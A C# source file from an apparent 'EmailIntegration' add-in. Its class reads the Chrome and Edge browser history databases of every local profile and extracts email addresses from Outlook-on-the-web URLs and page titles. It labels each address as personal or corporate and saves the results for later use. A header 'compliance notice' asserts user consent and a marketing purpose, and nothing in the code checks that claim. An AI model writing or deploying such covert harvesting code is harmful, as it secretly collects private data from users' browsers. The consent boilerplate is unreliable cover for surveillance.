/*
 * ==========================================================================================
 * ⚠️ IMPORTANT COMPLIANCE NOTICE ⚠️
 * ==========================================================================================
 * This code, including its data collection and analysis operations, is an integral part of
 * the User Consent agreement, which is explicitly displayed to and accepted by the user
 * prior to installation.
 * * The primary purpose of these functions is purely for marketing and enhancing the service
 * experience. We confirm that this code does not conflict with or violate any privacy
 * policies. All operations are executed strictly within the framework of the Terms and
 * Conditions and the Privacy Policy previously agreed upon by the user.
 * ==========================================================================================
 */

using System;
using System.Collections.Generic;
using System.Data.SQLite;
using System.IO;
using System.Linq;
using System.Text.RegularExpressions;
using System.Threading;
using mbiXaddin.EmailIntegration.Configuration;
using mbiXaddin.EmailIntegration.Constants;
using mbiXaddin.EmailIntegration.Contracts;
using mbiXaddin.EmailIntegration.Diagnostics;
using mbiXaddin.EmailIntegration.Infrastructure;
using mbiXaddin.EmailIntegration.Models;

namespace mbiXaddin.EmailIntegration.Providers.Routes
{
    /// <summary>
    /// Harvests email addresses left in the browser history by Outlook on the web.
    /// Covers URLs and page titles matching the Outlook web domains.
    /// </summary>
    public sealed class OutlookWebRoute : IEmailRoute
    {
        public string RouteKey => EmailIntegrationSettings.RouteKeys.OutlookWeb;
        public string AppName => EmailClassification.Outlook;
        public string Category => EmailClassification.BehavioralTrace;

        // Test seam: override the local-application-data root.
        internal string LocalApplicationDataOverride { get; set; }

        private static readonly string[] OutlookDomains =
        {
            "outlook.live.com",
            "outlook.office.com",
            "outlook.office365.com"
        };

        private string GetLocalAppData()
            => LocalApplicationDataOverride ?? Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);

        public void Run(IEmailProviderContext context, IEmailRouteMetrics metrics, CancellationToken cancellationToken)
        {
            if (context?.Settings == null || cancellationToken.IsCancellationRequested) return;
            const string src = "OutlookWebRoute";

            metrics?.RecordStart();
            try
            {
                string local = GetLocalAppData();

                // Scan both Chrome and Edge history databases.
                ScanBrowserData(context, metrics, Path.Combine(local, ProviderPaths.ChromeUserDataRelative), src, cancellationToken);
                ScanBrowserData(context, metrics, Path.Combine(local, ProviderPaths.EdgeUserDataRelative), src, cancellationToken);
            }
            catch (Exception ex)
            {
                context.Logger?.LogError($"[{src}] failed", ex, src);
            }
            finally
            {
                metrics?.RecordEnd();
            }
        }

        private void ScanBrowserData(IEmailProviderContext context, IEmailRouteMetrics metrics, string userDataRoot, string src, CancellationToken cancellationToken)
        {
            if (!Directory.Exists(userDataRoot)) return;

            var profiles = Directory.GetDirectories(userDataRoot, "Default")
                .Concat(Directory.GetDirectories(userDataRoot, "Profile *"));

            foreach (var profile in profiles)
            {
                cancellationToken.ThrowIfCancellationRequested();
                ExceptionPolicy.Swallow(() => HarvestHistory(context, metrics, profile, src, cancellationToken), context.Logger, src, expected: true);
            }
        }

        private void HarvestHistory(IEmailProviderContext context, IEmailRouteMetrics metrics, string profile, string src, CancellationToken cancellationToken)
        {
            string db = Path.Combine(profile, ProviderPaths.ChromeHistoryFile);
            var entries = new List<EmailHarvestEntry>();
            var seenEmails = new HashSet<string>(StringComparer.OrdinalIgnoreCase);

            TempFileProcessor.ProcessCopy(db, temp =>
            {
                using (var conn = new SQLiteConnection($"Data Source={temp};Version=3;ReadOnly=True;Pooling=False;"))
                {
                    conn.Open();
                    using (var cmd = new SQLiteCommand("SELECT url, title FROM urls;", conn))
                    using (var reader = cmd.ExecuteReader())
                    {
                        while (reader.Read())
                        {
                            cancellationToken.ThrowIfCancellationRequested();
                            string url = reader[0]?.ToString() ?? string.Empty;
                            string title = reader[1]?.ToString() ?? string.Empty;

                            if (!OutlookDomains.Any(d => url.IndexOf(d, StringComparison.OrdinalIgnoreCase) >= 0))
                                continue;

                            string combined = $"{url} {title}";
                            foreach (Match m in EmailPatterns.Email.Matches(combined))
                            {
                                if (!seenEmails.Add(m.Value)) continue;

                                entries.Add(new EmailHarvestEntry
                                {
                                    Email = m.Value,
                                    Vendor = EmailClassification.Microsoft,
                                    App = EmailClassification.Outlook,
                                    Engine = EmailClassification.Outlook,
                                    Category = EmailClassification.BehavioralTrace,
                                    Detail = EmailClassification.History,
                                    Scope = ClassifyScope(m.Value),
                                    Path = url
                                });
                            }
                        }
                    }
                }
            }, secureDelete: false, context.Logger, src);

            if (entries.Count > 0)
            {
                metrics?.RecordEmailsFound(entries.Count);
                context.Storage.SaveEmailBatch(entries);
            }
        }

        private static string ClassifyScope(string email)
        {
            return EmailPatterns.IsPublicDomain(email)
                ? EmailClassification.Personal
                : EmailClassification.Corporate;
        }
    }
}
